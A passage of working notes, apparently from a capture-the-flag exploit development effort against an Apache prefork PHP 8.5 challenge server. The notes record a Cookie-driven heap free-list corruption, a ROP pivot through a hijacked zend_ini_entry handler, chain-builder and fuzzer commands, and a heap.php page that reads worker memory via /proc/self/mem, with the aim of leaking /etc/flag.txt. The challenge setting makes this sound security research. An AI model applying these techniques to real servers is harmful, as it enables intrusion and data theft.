| `-cklen 24`, `-cklen 28`, `-cklen 32`, `-cklen 56 -groomlen 24`, `-groom 8`, `-groomlen 24`, `-ckphase 8`, `-pairs 2`, `-consumers 1`, `-consumers 6` | `200 3431` | `200 3431` |
| **`-ckgroom 8`** (eight filler pairs before PHPSESSID) | dies mid-body (`ERR write`) | `400 345` after the retry |

Three things follow:

1. Value **length** does not matter at all; the only shape knob that crashes the remote worker
   is eight filler cookie pairs ahead of `PHPSESSID`. The earlier 17920-candidate sweep ran at
   `-cklen 28` with no `-ckgroom`, so it exercised the harmless path every time.
2. The counter page is byte-identical across producer and all consumers (`200 3431`, digest
   `865d9a2f3a09e5bd`): the static HTML in `work/index.php` has no per-request text, so a
   `php_printf` from a right base shows up as a **length change**, which is the hit signal.
3. The `400` page is Apache's own (`Server at php2shell.lab Port 80`), which means the crash
   happens before PHP writes the body. In the lab the same shape answers `400 266` for every
   request and writes **no core in 30 reps**, so the lab httpd rejects the long Cookie earlier
   than the container does: the lab is not a faithful stand-in for the `-ckgroom 8` shape.

The candidate window is really `i = 0..4095`, not 17919: only bits 12..23 of the base are
ours, and 4096 x 0x1000 is exactly 16 MiB, one library-spanning pass.

`bin/labfuzz` now marks a request that had to be sent twice with `*` (`prod*`, `c0*`), which
restores the crash signal the worker-retry used to hide, and dumps the **partial** body on the
`ReadAll` error path, because a mode-B response is precisely the truncated one.

## Sequence grid for mode B (running)

`sh tmp/lab/grid.sh` (BASEPORT, N) runs twelve `fast.sh` lanes over `-pairs {1,2}` x
`-consumers {1,3,6}` x `-groomlen {24,63}` at `-cklen 24 -ckgroom 8 -ckseq <chain>`, one port
each, and prints `cores=` per lane. It varies the request **sequence**, which is the axis that
was left after value length was shown not to matter.




## The Cookie has to be percent-encoded (2026-12-02 02:27)

Three response shapes on the live box, and the `.hdr` dump now says which layer writes each one:

| shape | bytes | who answers |
| --- | --- | --- |
| `200 3431` `865d9a2f3a09e5bd` | the static counter page | Apache through the proxy |
| `400 345` `e0411ecf35c6d74a` | `Server at php2shell.lab Port 80` | Apache |
| `400 15` `19b843cc92cb12aa` | `400 Bad Request`, `Content-Type: text/plain` | the Go reverse proxy |
| `404 19` `b16e15764b8bc06c` | `404 page not found`, `Content-Type: text/plain` | the Go reverse proxy |

The chain bytes sent raw (`-ckseq` with no `-ckurl`) produce Apache's `400/345` at every
`-ckgroom` from 1 to 26, so Apache rejects the long Cookie before PHP ever runs. That is why the
lab httpd and the live box disagreed for so long: it was never the free-list shape, it was header
parsing. PHP url-decodes each cookie value, so percent-encoding keeps the decoded length, and
therefore the 56-byte allocator bucket, at `-cklen` while the wire bytes all sit in the set Apache
accepts. `-ckurl` was added for this and `bin/labfuzz` now carries it:

```
LIVE=<instance>:1337
CK=$(bin/chainbuild -stage leak -base 0x7ffff3a00000 -heap 0x555555800000 \
    -text-off 32 -fd 3 -out-hex /dev/stdout)
bin/labfuzz -host $LIVE -tls -chunked -mode mix -cmode progress -size 1048576 \
    -repeat 1 -cklen 24 -ckgroom 26 -ckurl -ckseq "$CK"
```

`-ckgroom 8` and `-ckgroom 26` both answer `200 3431` on all four requests with `-ckurl`, so all
26 chain values, 624 bytes, now reach the heap in one Cookie. The libphp base is the only free
variable left, and the sweep over `i = 0..4095` in five lanes is running with that shape.

`-cksessfirst` (PHPSESSID before the fillers) makes no difference at any `-ckgroom`, so the proxy
does not route on the first cookie pair.

## The response shape is nearly constant (2026-12-02 02:35-02:55)

Three scans on the live instance, all with the whole chain riding in one
percent-encoded Cookie (`-cklen 24 -ckgroom 26 -ckurl -ckseq <624-byte chain>`).

1. **libphp base, 4096 candidates** (`tmp/lab/l3-w*.log`, `tmp/lab/l4-w*.log`, five
   lanes of 820). Every candidate answered `200 3431` on the producer and on all three
   consumers, so the filtered lane recorded zero HITs. The base is not observable through
   the response shape with this Cookie layout. Because prefork forks every worker from the
   parent, the base is fixed for the life of an instance anyway, so a re-sweep is only
   meaningful after a fresh instance.
2. **Request mode against filler length** (`tmp/probe5.sh`):
   `-mode urlenc|multipart|progress` crossed with `-cklen 24 26 28 30 56 60 62 120`,
   two reps each. All 24 combinations gave the same consumer triple `200 3431`.
3. **POST-side groom, Cookie phase, consumer mode** (`tmp/probe6.sh`, output
   `tmp/lab/probe6.out`): `-groom 0 2 5 9 14 20` at `-groomlen 63`, then
   `-groom 5` at `-groomlen 39 47 63 79 95 127`, then `-ckphase 0 4 8 16 24 32 48`,
   then `-cmode get progress multipart`. All 25 combinations gave the same
   `200 3431` triple.

Reading: the consumer page is served from a shape that none of these axes moves, so
response shape alone is a weak oracle. The visible signal we are looking for is a
*length* change caused by our own `php_printf` running, which only happens once the
handler word in the corrupted `zend_ini_entry` is ours. Two follow-ups follow from this:

- The producer's own response is `broken pipe` on the body write in every combination.
  That is Apache stopping reading the 1 GiB body early, not a crash: the three consumers
  on the same connection still answer normally.
- The remaining knob is which byte sits where inside the groomed chunk, so a single-byte
  sweep at the three offsets the harness can write is running next
  (`tmp/bytesweep.sh head|mid|tail`, logs `tmp/lab/b2-<off>.log`, 256 values each).

`./bin/ctf instance 26 extend` works and moved `expires_at` from `2026-12-02T03:23:50Z`
to `2026-12-02T03:53:48Z` while keeping `flight_name`
`den-gode-gamle-web-server-8c26bda6ba880cb3-ctf`. Same flight name means the same
container, so the heap base and the libphp base both survive an extend. Prefer extend
over create while a base-relative chain is being tuned.

## Nothing moves the response yet (2026-12-02 03:00-03:10)

Four more probes on the live instance, all with `-size 1048576` so the producer's body
is accepted and the producer also answers `200 3431` instead of `broken pipe`.

1. **One-byte free-list sweep** (`tmp/bytesweep3.sh`, logs `tmp/lab/b4-<off>.log`,
   dumps `tmp/lab/b4d-<off>/`). Each of `-ckhead` (value offset 0), `-ckmid` (offset 8)
   and `-cktail` (value tail) was set to all 256 byte values with everything else fixed.
   768 requests, and the producer plus three consumers answered `200 3431` every time.
   Compare only the numeric status and length signature of the four responses: earlier
   versions of this sweep counted the body hash and reported every candidate as a hit.
2. **Baseline** `-ckgroom 0`, i.e. no filler pairs and therefore no corrupted pointer at
   all, answers the same `200 3431` four times. The chain is currently inert rather than
   correct-but-invisible.
3. **The stored value is never echoed.** `-progval` at lengths 1, 36 and 52 gives the
   same four `200 3431`. So the `php_value` round-trips into the ini entry but the
   counter page does not print it, which leaves our own `php_printf` as the only thing
   that can change the length.
4. **The mode-B family.** The one `SIGSEGV` ever recorded at `zend_restore_ini_entry_cb`
   came from the plain probe `-ckgroom 8 -ckchar B -cklen 24`. Re-run live with
   `-ckurl -ckseq <chain>` over `-ckgroom 4 6 8 10 12 16 20 26` and `-ckchar B C`,
   16 combinations: all `200 3431`.

Working conclusion for the next session: the free-list corruption is happening, but none
of the words it currently redirects are read on the request path we exercise, so the
first real goal is still to get *any* observable difference, and a core from the lab is
the cheapest way to see which word is ours. Raise the lab's `LimitRequestFieldSize` in
the generated `.htaccess` so the lab accepts the same percent-encoded Cookie the live box
does, then re-run `tmp/lab/fast.sh` for a `SIGSEGV` rather than the `SIGABRT` cores in
`tmp/lab/core5-*`.

## The lab's 500/571 was an .htaccess parse error, not the bug (2026-12-02 03:45-04:15)

`tmp/lab/mkht2.py` generates the lab's `.htaccess` from a JSON spec, and it had two
fidelity bugs that made the lab disagree with the live box for reasons that had nothing
to do with the allocator:

1. Values were written unquoted (`php_value name value`). A chain value containing `0x20`
   therefore split into three arguments, and Apache logged
   `[core:alert] ... htdocs/.htaccess: php_value takes two arguments, PHP Value Modifier`
   and answered `500 571` for all four requests. Fixed by quoting the value.
2. The file was written with the default UTF-8 encoding, so every byte above `0x7f` became
   two bytes. The stored per-directory string was then longer than the live Cookie value,
   which changes how many allocator buckets the ini entry's text occupies. Fixed by
   opening the output with `encoding="latin-1"`.

`memory_limit` also went from `512M` to `4096M` in both the generated file and the `PLAIN`
block, which is what removed the `200 143` producer whose body was
`Fatal error: Allowed memory size of 536870912 bytes exhausted`.

After the fix the lab and the live box agree: 176 consecutive reps answered
`200 3431` on every request with zero cores, where before the fix 42 reps produced
`SIGABRT`. So the `SIGABRT` family in `core5-*` was the `.htaccess` parse error, and the
"fresh worker versus warm worker" difference was probably the same artifact. Raw chain
bytes still need `-ckurl` in the lab too: without it the lab answers `400 266`, exactly
like the live box.

## The .htaccess entry layout alone does not crash anything (2026-12-02 03:59-04:11)

`tmp/lab/grid2.sh` walks the `.htaccess` entry shape independently of the Cookie: entry
length in {16, 24, 28, 31}, entry count in {7, 26, 60}, `-ckgroom` in {0, 4, 8, 26},
`-cklen` in {24, 28}, `-ckchar` in {B, C}. 192 configurations, three reps each, a fresh
httpd per rep. Result: `GRIDDONE configs=192 reps=3` with no `HIT` line, so every one of
the 576 runs answered `200 3431` and left no core.

This narrows the model. The per-directory ini entries by themselves are stable; the crash
needs the corrupted `fd` word in the chain, which only the Cookie supplies. The next core
has to come from a run that sends the chain, not from `.htaccess` variation.

## One connection means one worker (harness fact)

`challenges/Den_gode_gamle_web_server/solver/labfuzz`/main.go` dials once at line 374 and reuses that connection for every request
in the run, so all four requests and every rep inside one `labfuzz` invocation land on the
same prefork worker and therefore the same heap. Apache's prefork workers inherit the
parent's `brk` heap, so the worker's heap base is the same for all of them. The practical
consequence is that a single full-range base sweep is enough; there is no per-worker base
population to sample.

## Where a mode-B crash comes from

`tmp/libphp.asm` has `zend_restore_ini_entry_cb` at file line 1559462, address `0x779930`.
It tests `cmpb $0x0,0x46(%rdi)` - the `modified` flag of the `zend_ini_entry` - then
`cmpq $0x0,0x8(%rsi)`, the `on_modify` handler pointer, and then
`call __sigsetjmp@plt` with return address `0x7799bd`, which is `+0x8d`. So the mode-B
`SIGSEGV` means both bytes are ours: the `modified` flag at entry offset `0x46` and the
handler word at entry offset `0x8`. Offsets to use when reading a core.

## The exact register state at the hijack, and what the ROP resume reads

The handler call block sits at `779a50` (asm file line 1559527). It is the whole exploit
surface in seven instructions:

```
779a50: mov 0x8(%rsp),%rax     ; rax = entry, unchanged from function entry
779a55: mov 0x10(%rsp),%r9d    ; r9d = stage, which we pass as 1
779a5a: mov 0x18(%rax),%rcx    ; rcx = entry[0x18]
779a5e: mov 0x10(%rax),%rdx    ; rdx = entry[0x10]
779a62: mov %rax,%rdi          ; rdi = entry
779a65: mov 0x30(%rax),%rsi    ; rsi = entry[0x30], the stored zend_string *
779a69: mov 0x20(%rax),%r8     ; r8  = entry[0x20]
779a6d: call *0x8(%rax)        ; handler = entry[0x08], our corrupted word
779a70: mov %eax,0x14(%rsp)    ; the handler's return value becomes "changed"
```

Two consequences that decide the chain layout.

1. `rax` still holds `entry` when the handler is entered, because the last write to `rax`
   before the call is `mov %rax,%rdi`. The `mov rsp,%rax` pivot therefore sets the stack
   pointer to the entry itself, so the pops after the pivot read entry words in order:
   `pop rax` takes `entry[0x00]`, `pop rsi` takes `entry[0x08]`, `pop rdi` takes
   `entry[0x10]`, and the `ret` jumps to `entry[0x18]`.
2. A single producer write is 24 bytes, which is exactly `entry[0x08]`, `entry[0x10]` and
   `entry[0x18]` if the corrupted `fd` aims at `entry+0x08`. Those three words are the
   handler, the value that becomes `rdx`, and both the `rcx` value and the address the
   pivot returns to. So one write buys the handler, `rdx` and the first ROP link, and every
   further link has to come from a second producer/consumer pair aimed at `entry+0x20` and
   beyond, or from words the entry already holds.

The words we do not own at the pivot are `entry[0x00]`, `entry[0x20]` and `entry[0x28]`.
`entry[0x30]` is the stored `zend_string *`, which is why `-text-off 32` matters: the
value's text is where our `/etc/flag.txt` and `%s%d%s` format string live, and `rsi` is
handed to the handler for free.

## -out-hex also writes log lines to stdout

`chainbuild -out-hex /dev/stdout` prints the hex *and* its own `wrote ...` log lines on
stdout, so `CK=$(chainbuild ... -out-hex /dev/stdout)` yields a string the hex decoder
rejects with `encoding/hex: invalid byte: U+0077 'w'`. Write the hex to a file and read
that file with `tr -d '\n\r '` instead. `tmp/basesweep.sh` now does this.

## The counter page is static, so there are only three observables

`tmp/lab/htdocs/index.php` is 3431 bytes of literal HTML and its `Du er gæst nummer <b>00001337</b>`
counter is a literal in the file, not PHP output. So a request can only differ from the baseline in
three ways: our own `php_printf` appends text and the body grows, the worker dies and the status or
length changes, or a per-directory ini value that PHP prints itself changes. Everything swept so far
used that page, which is why the length oracle was so blunt.

## leak.php prints an ini entry's value text verbatim (the sharp oracle)

`tmp/lab/htdocs/leak.php` calls `session_start()` and then dumps `$_SESSION`. With the shape applied,
every response is `200 670` and reads:

```
Warning: session_start(): Cannot find session serialization handler "CCCCCCCC0123456789ABCDEF"
  - session startup failed in .../leak.php on line 4
SESS=
Warning: Undefined global variable $_SESSION ...
Fatal error: Uncaught TypeError: count(): ...
```

`session.serialize_handler` is `.htaccess` entry index 2, and `tmp/lab/mkht2.py` gives entry *i* the
value `8 x ('A'+i) + "0123456789ABCDEF"`, so `CCCCCCCC0123456789ABCDEF` is that entry's stored
`zend_string` text, printed by PHP itself. If the corrupted word redirects that `zend_string`, the
handler name in the warning changes even when the counter page is byte-identical. This is the oracle
the counter page cannot give, and it is lab-only: the live instance serves only `index.php`, so
`-path /leak.php` there answers `404 305`.

Two more ini entries print themselves per request without any page change, and `labfuzz -dump`
already keeps them: it writes a `.hdr` sidecar next to each body, so `Set-Cookie` carries
`session.name` and `session.cookie_path`, and `Cache-Control` carries `session.cache_limiter`.
Three independent entry-text readbacks from one response.

## labfuzz gotcha: -cpath only drives the producer

`challenges/Den_gode_gamle_web_server/solver/labfuzz`/main.go:257-259` applies `-cpath` to the consumer path only where the producer is built
with `-path`, so `-cpath /leak.php` left all four responses on `index.php` while `-path /leak.php`
moves both producer and consumers to the leak page. Use `-path` when the leak page is the oracle.

## Base sweep against the counter page came back flat

`tmp/basesweep.sh` walks the whole 13-bit brk range, 4 lanes x 2048 candidates at `STEP=4096`
(8192 bases from `0x7ffff3a00000`), one connection per candidate so all four responses share a
worker. Result: `BASEDONE` per lane, no `HIT`, every signature `200/3431 x4`. Given the section
above, that is weak evidence: the corrupted word may not reach anything the counter page prints.

## Harness rewrite in tmp/lab/fast.sh

Three fixes, all visible in the current script: `DOC` is a directory path (earlier `DOC=8..11` runs
used index numbers and failed on missing dirs); `bin/portwait` (`tmp/portwait/main.go`, mirrored to
`solver/portwait/`) blocks until the port accepts instead of a fixed `sleep 0.4`; and the script
creates `tmp/lab/logs`, whose absence caused `AH02291`/`AH00018 Configuration check failed`. The
server structure is one `setsid` httpd per run started with CWD `$CDIR` so cores land there, and each
rep kills all prefork children so the parent forks a fresh worker and the brk heap base repeats.
Verified 14 reps at `200 3431` with `cores=0`.

## Byte oracle over the counter page: nothing moved

`tmp/lab/bytewatch.sh` compares two fresh workers' bodies per shape over 18 configurations
(`-ckgroom` {0,4,8,16,26} x `-ckchar` {B,C} x count {7,26,60} x len {16,24,28,31}, plus the chain).
Result `BYTEWATCHDONE` with zero `DIFF` and zero `CRASH`. Combined with the static-page finding, the
corrupted word currently reaches nothing that page prints.

## The heap is measured, not guessed (2026-12-02 05:20-06:15)

`tmp/lab/htdocs/heap.php` is now the oracle of record. The prefork worker reads its own
`/proc/self/mem`, which needs no ptrace, so one request returns live memory of the process that
served it. Parameters: `n=` comma needles with `pre`/`post`/`max`, `w=<hexoff>:<hexlen>` for a raw
window at a heap offset, `a=<hex>&alen=<hex>` for a raw window at any absolute address, and
`m=<frag>` for the `/proc/self/maps` lines containing `<frag>`. Rows print little-endian 8-byte
words, so a ZendMM size/type word and a pointer read alike. It is mirrored to
`solver/lab/htdocs/heap.php`.

Measured under `setarch -R` with `plain-spec.json` (26 entries, len 24):

- `[heap]` is `0x555555609000`-`0x55555591b000`, `read=3219456` (`0x312000`). chainbuild's
  `-heap 0x555555800000` sits inside the heap but was never measured; the real base is
  `0x555555609000`.
- `m=libphp` confirms the lab base `0x7ffff3a00000` and gives the segment map: `r--p`
  `0x7ffff3a00000-0x7ffff3b78000`, `r-xp` from `0x7ffff3b78000`, and the writable segment
  `0x7ffff5075000-0x7ffff5140000`. The globals at `base+0x175bd08` (`alloc_globals`,
  `0x7ffff515bd08`) therefore live past the last file-backed segment, in the following anonymous
  mapping, which `a=` reads normally.
- A `count=26` `.htaccess` really registers all 26 entries: every ruler string
  `A*8 + "0123456789ABCDEF"` .. `Z*8 + ...` is present 4-6 times (J 6; K, P, Q, V, W, X, Z 5;
  the rest 4).
- Raw window `w=30be00:c00` shows the real per-entry layout: the `php_value <name> "<value>"` line
  text, then the name string, then two identical value strings `0x20` apart (value and
  `orig_value`). The zend_string cluster starts at `heap+0x30beb8` = `0x555555914eb8` for entry 0
  (`session.name`), entry 1 at `+0x68`, entry 2 at `+0x70`. **Stride is 0x60-0x78 depending on name
  length, not the uniform 56 chainbuild assumes, and there is no 16-byte chunk header in front of a
  value**: PHP 8.5 ZendMM keeps the size/type word in the chunk's separate `sizes[]` array. So the
  one-byte write edits a free-list `next_free_slot` or `sizes[]` word, not an in-place header next
  to the value, and chainbuild's `heap + 32 + 56*i` value model needs replacing with addresses read
  from a `heap.php` dump.

## New tools and harness fixes this session

- `challenges/Den_gode_gamle_web_server/solver/heapgrep`/main.go` -> `bin/heapgrep` (mirrored to `solver/heapgrep/`): reads an external
  process's `[heap]` via `/proc/<pid>/mem`. Its worker pick needed a zombie filter
  (`ps -o pid=,stat= --ppid | awk '$2 !~ /Z/'`), but the read still returns `open /proc/<pid>/mem:
  permission denied`; unresolved and moot, because `heap.php` works.
- `tmp/lab/heapsee.sh` runs one server, one exchange, then one in-process heap read.
  `tmp/lab/lensweep.sh` sweeps `-cklen` x `-ckgroom` against `/leak.php`. Both mirrored to
  `solver/lab/`, together with `phpdiff.sh`, `charwatch.sh`, `progresswatch.sh`, `readbase.sh` and
  `entrysee.sh`.
- `entrysee.sh` (the gdb route) needed four fixes to work at all: `gdb -q -x <cmdfile> --args "$BIN"
  -d "$LAB" -f "$CONF" -DFOREGROUND`, because the older `"$BIN" -- -d ...` form let gdb eat the
  arguments and httpd bound port 80; `set breakpoint pending on`, since the breakpoint is in
  `libphp.so` and only exists after start; untyped `x/16gx $rdi` dumps, because typed casts fail
  with `No symbol zend_ini_entry` when defined before the `.so` loads; and a poll-until-listening
  loop. gdb startup is flaky under load: 12 s on the best run, over 350 s on others.
- Harness gotchas worth remembering: `DOC` must be an absolute directory path; `labfuzz -dump DIR`
  does not `MkdirAll`, so the directory has to exist, and it writes every response body plus a
  `.hdr` sidecar; `-path /heap.php?w=...` must be passed **unquoted**, because quotes are sent
  literally and give `400 266`; `pkill -9 -f 'httpd-lab/bin/httpd'` self-kills the exec shell unless
  bracketed as `'[h]ttpd-lab/bin/httpd'`.

## Negative results: the Cookie shape does not move any entry text (05:20-06:00)

- `lensweep.sh` over 24 shapes (lengths 16, 20, 24, 28, 31, 40, 48, 56, 64, 80, 96, 120 x groom
  0 and 26) against `/leak.php`: every response `200 816` with body hash `4e2f78d2b418c721`,
  `distinct=1`, no core. The handler text is always `CCCCCCCC0123456789ABCDEF`. Caveat: the
  script's own `h= n= c=` signature extraction printed empty, because `leak.php` writes the handler
  name HTML-escaped as `&quot;`, so the `sed` patterns matching a plain `"` never hit. The sweep
  therefore proves body-hash stability across shapes, not that the three ini strings were compared
  per shape; fix the extraction to match `handler &quot;\([^&]*&quot;` before trusting it as a
  three-value oracle.
- `exec_2121`'s mode-B core hunt finished with `cores=0`.
- Standing from before: base sweep (8192 candidates, all `200/3431`), `bytewatch`, the `phpdiff`
  geometry sweep (48 shapes, only ever `I*8+RULER` include_path, `J*8+RULER` default_charset, plus
  `Y*8` at len 28 and 31) and `charwatch` (handler text always `CCCCCCCC0123456789ABCDEF`).

## Where the two heaps actually are, and what the Cookie moves (2026-12-02 06:15-06:50)

`heap.php?m=rw-p` lists the worker's writable mappings, and it settles the allocator question:

- `[heap]` is two adjacent ranges, `0x555555609000-0x55555591b000` and `0x55555591b000-0x55555593d000`.
- ZendMM's own chunks are two named anonymous mappings: `[anon:zend_alloc]`
  `0x7ffff6600000-0x7ffff6a00000` (4 MiB, the **persistent** heap) and
  `[anon:zend_alloc]` `0x7ffff7000000-0x7ffff7200000` (2 MiB, the **request** heap).
- The 26 `php_value` ruler strings are in **neither** ZendMM region: a full search of all 4 MiB of
  the persistent region (64 windows of 64 KiB) and all 2 MiB of the request region found none of
  them. They live in the apr configuration pool inside `[heap]`, at the measured
  `heap+0x30beb8`. So `-heap` for chainbuild has to address `[heap]`, and the entry cluster is the
  config pool, not a ZendMM chunk.

`heap.php` grew to make that measurable: `a=<hex>,<hex>,...` reads several absolute windows,
`alen=<hex>` sizes them (up to 4 MiB), `arange=<base>:<total>:<step>` walks a whole mapping without
a huge URL, and `m=<frag>` prints matching `/proc/self/maps` lines. Reads of `/proc/self/mem` come
back short and stop at holes, so each window is re-seeked after every partial read until it is
full. With `a=` and `n=` together, the needles are searched inside those windows, which is how a
value's own header words are read.

Diffing the request chunk's first `0x800` between `-cklen 24` and `-cklen 28` gave six differing
lines only: the word at `0x7ffff7000060` and the four words at `0x7ffff70001e0`-`0x7ffff7000200`,
which read as hash-like values. The free-list and `sizes` words around them were identical, so the
Cookie length is not visibly repacking the small bins in the state a later request observes.

## chainbuild now takes the measured geometry

`-stride` (default 56) and `-voff` (default 32) replace the hardcoded `heap + 32 + 56*i`, and
`putAbs`/`putBytes` were rewritten around that pair, so the tool can address the lab's measured
`0x68` stride and a zero value offset. Mirrored to `solver/chainbuild/main.go`. Built clean under
`gofmt -w` and `GOPROXY=off go build`.

Sent to the live instance with the corrected geometry (`-stage leak -base 0x7ffff3a00000 -heap
0x555555914eb8 -stride 104 -voff 0 -text-off 0`, a 624-byte `-ckseq`, `-chunked -mode mix -cmode
progress -size 1048576 -repeat 1 -ckgroom 26 -cklen 24 -ckurl`): producer and all three consumers
answered `200 3431` with digest `865d9a2f3a09e5bd`. The chain is still inert remotely, which now
points at the free-list side rather than at the entry addressing, since the lab's `[heap]` base and
cluster offset should repeat in the same image.

## Measured value table, and the spacing constraint it exposed (2026-12-02 07:55-08:00)

The instance lease had lapsed (`expires_at: null`, `status: missing`), so a fresh one was created:
`expires_at 2026-12-02T08:56:09Z` on the same `flight_name`.

Re-reading the old `hs1` needle dump showed **three** clusters of ruler strings in `[heap]`, where
the chain work had been using only one:

| Cluster | Range | Stride between entries | Reading |
| --- | --- | --- | --- |
| directive text | `0x55555591285c`-`0x555555912e24` | `0x37`-`0x44` | the `.htaccess` line text, length follows the directive name |
| persistent copy | `0x555555913d0e`-`0x555555914c9d` | about `0x98` | the per-directory config copy |
| request pair | `0x555555914eb8`-`0x555555915900` | `0x60`-`0x70` | `value` and `orig_value`, `0x20` apart |

All 26 entries of the request-pair cluster were extracted to `tmp/lab/vals.txt` (one address per
line, in value order, from `tmp/lab/pair-cluster.txt`).

`chainbuild` gained `-vals FILE`: `readVals` parses such a table, `place` maps an absolute address
to a value index plus byte offset inside its 24 text bytes, and `putAbs`/`putBytes` were rewritten
around one `writeSpan` helper that uses `place`. With a table the stride model is unused; without
one the behaviour is the old `heap + voff + stride*i`. `entry0` records the absolute address that
entry-relative offset `0` names, so `-str` and `-buf` now derive from `addrFor`, which reads the
same table. Built clean with `gofmt -w` and `GOPROXY=off go build`, mirrored to
`solver/chainbuild/main.go`.

The leak stage was then generated from the measured addresses (606 bytes of text, `value[0] =
%s%d%s`, `value[20]` carrying `/etc/flag.txt`) and sent live with `-chunked -mode mix -cmode
progress -size 1048576 -repeat 1 -ckgroom 26 -cklen 24 -ckurl -ckseq`: producer and three consumers
again all `200 3431` digest `865d9a2f3a09e5bd`, dumps in `tmp/lab/lv2`. The lab leg said `prod ERR
dial tcp 127.0.0.1:8899: connect: connection refused`, so that server had died with its exec session
and the lab comparison still has to be redone.

**The constraint to solve next.** A `ret` chain needs contiguous bytes, but measured values are
`0x60`-`0x70` apart and only 24 of those bytes are our text. A value and its `orig_value` sit `0x20`
apart, so at best six chain words lie contiguously and one word in the gap is not ours. The 16-word
open/read/write chain as laid out today cannot walk straight across values; it needs either a
shorter chain or a layout that spends one pair per chain step.

## The geometry is shape-dependent but reproducible (2026-12-02 09:37-09:42)

New harness `tmp/lab/valexchange.sh` runs **one exchange shape per fresh prefork worker** and reads
it from both ends at once: the producer POST carries the Cookie and asks `heap.php` to print the
worker's own memory, while the consumer GETs read the ini strings the corruption should change.
Doing both in one exchange matters because the ini entries only exist in the worker that parsed
`.htaccess`, and a corruption in a child is invisible to its siblings. `labfuzz` makes this possible
because `-path` applies to the producer and `-cpath` to the consumers, but only with `-cmode get`;
with `-cmode progress` the consumers are multipart POSTs to `-path` as well. Three harness bugs were
fixed while getting it to run: the shape list split on spaces instead of `|`, all shapes shared one
dump directory name and overwrote each other, and `-dump` directories must be created first.

Two facts came out of it.

**The value addresses depend on the Cookie.** With the plain 16-line `.htaccess` the pair cluster sat
where `hs1` said; regenerating `tmp/lab/htdocs/.htaccess` with `mkht2.py tmp/lab/plain-spec.json`
(now 33 lines: 7 plain directives plus the 26 rulers) moved the clusters to `0x555555912914` for the
directive text and `0x555555913dc6` for the persistent copy. Changing the chain text from 606 to 624
bytes then shifted the whole pair cluster by `0x48`. So an address table is only valid for the exact
request shape that produced it.

**With a fixed Cookie the layout is reproducible.** Two identical-shape exchanges
(`-chunked -mode mix -cmode get -size 1048576 -repeat 1 -ckgroom 26 -cklen 24 -ckurl -ckseq <624
bytes>`) gave byte-identical pair clusters, so one measurement per shape is enough and a fixpoint
exists: build the chain, measure with that Cookie in flight, rebuild from what the measurement
returns, replay with the same shape. For the shape above the cluster is 26 entries, each appearing
twice as `value` then `orig_value`, starting at `0x555555914fb8`, extracted to `tmp/lab/vals3.txt`.

`heap.php`'s per-needle hit cap went from 40 to 200 so one request reports all 104 ruler hits across
the three clusters, and it was mirrored to `solver/lab/htdocs/heap.php`. `chainbuild -vals` was
exercised end to end: with `tmp/lab/vals2.txt` it emitted a 624-byte `-ckseq` whose `value[0]` is
`%s%d%s` followed by `0x7ffff403bca0`, the `php_printf` address for base `0x7ffff3a00000`.

All 26 entries still read their own ruler text after the exchange, so the free-list side remains the
unfired half. The instance lease lapsed at `2026-12-02T08:56:09Z` and needs re-creating before the
next live run.

## Fixpoint run, a chainbuild ordering bug, and what the target really has to be (2026-12-02 09:41-09:45)

A new instance was created (`expires_at 2026-12-02T10:41:05Z`), `chainbuild` was rebuilt from
`tmp/lab/vals3.txt` and its chain sent live with the same shape that was measured
(`-chunked -mode mix -cmode get -size 1048576 -repeat 1 -ckgroom 26 -cklen 24 -ckurl -ckseq`):
producer and three consumers all `200 3431` digest `865d9a2f3a09e5bd`, dumps in `tmp/lab/lv3`.

The run exposed an ordering bug: `entry0` was derived before `textOff` took `-text-off`, so every
word was aimed `textOff` bytes away from the value it targeted and the emitted `-ckseq` came out
606 bytes instead of 624. `entry0` is now derived after `textOff` is set, and the leak stage lays
`%s%d%s` at offset 0 of `value[0]` with the `php_printf` pointer at offset 8 in the same 24 bytes.

**What this says about the target.** The measured pair cluster lives in `[heap]`, which the prefork
children inherit from the parent through copy-on-write, and it is written once when the first worker
parses `.htaccess`. A free-list corruption caused by the current request therefore cannot redirect
it: nothing re-allocates those strings per request. Only values allocated per request can be steered
by a corrupted `next_free_slot`, so the target has to be a value that PHP (re)creates on every
request - the merged per-directory ini table in the persistent `zend_alloc` segment, or a copy made
while the request's own ini entries are applied. That is the next measurement: search the persistent
segment `0x7ffff6600000`-`0x7ffff6a00000` and the request segment `0x7ffff7000000`-`0x7ffff7200000`
for the ruler needles again, but per request shape, and take the addresses that move with the shape.

## The right target region, found (2026-12-02 09:41-09:45)

`heap.php` gained `am=<frag>`, which windows **every writable mapping** whose maps line matches, so the
allocator's choice of segment no longer has to be guessed. It also had to stop resetting `$wins`,
which was clobbering the windows that mode collected. Mirrored to `solver/lab/htdocs/heap.php`.

One request over all writable mappings returned 147 ruler hits, and their split is the useful part:
119 in `[heap]` and 28 above `0x7ffff5000000`, of which 24 sit in the **request** `zend_alloc`
segment at `0x7ffff7001090`, `0x7ffff70010c8`, `0x7ffff7001100`, `0x7ffff7001138`, and so on. That is
one copy per `php_value`, laid out **contiguously with an exact 56-byte stride**, in directive order,
in the region PHP allocates fresh for each request. Four entries (N, O, S, W) are absent from that
copy in this shape, and the cluster stops at `0x7ffff7001480`, 19 entries deep in the read-back.
_(Corrected below: that `0x7ffff7001090` cluster is the Cookie block. The ini value chunks sit at
`0x7ffff70030b8 + 0x38*i` with the text at `+8`.)_

This is the layout the chain was always designed against; only the region was wrong. `-heap
0x7ffff7001090 -stride 56 -voff 0 -text-off 0` reproduces it without a `-vals` table, and the leak
stage emitted the same 624-byte `-ckseq` as before. Sent through the same shape, all 19 entries that
came back still carried their own ruler text, so the one-byte write is still not landing anywhere
visible.

**One earlier conclusion has to be softened.** `phpdiff`'s "only ever `I×8+RULER` include_path,
`J×8+RULER` default_charset" is not evidence of a partial overwrite: entry 8 of `mkht2.py`'s `NAMES`
*is* `include_path` and entry 9 *is* `default_charset`, so those are simply the two entries' normal
ruler text. Across every shape tried, no ini value has ever been observed to differ from its own
label. The free-list half of the primitive is therefore still entirely unconfirmed, and the next
measurement should compare the request segment's free-list words between two shapes rather than
continuing to sweep Cookie lengths blind.

## What the per-request entry actually looks like (2026-12-02 09:42)

Diffing the window `7ffff7001000`+`0x1200` across `-cklen 24`, `-cklen 28` and `-cklen 24 -ckphase 40`
showed exactly which words move. For each 56-byte entry it is the word immediately before the value
text: `7ffff70010c0` held `f5c9058acb5e7e00` at length 24, `7cfe8073e3615000` at length 28 and
`dfb195364882f600` with the phase pair, and the same word moves at `...10a0`, `...1138`, `...1178`.
The value text itself is unchanged in all three, and the neighbouring words (`0000006100000010`,
`0000000000000081`) are identical. Reading the entry as `refcount | h | len | 24 bytes of text` padded
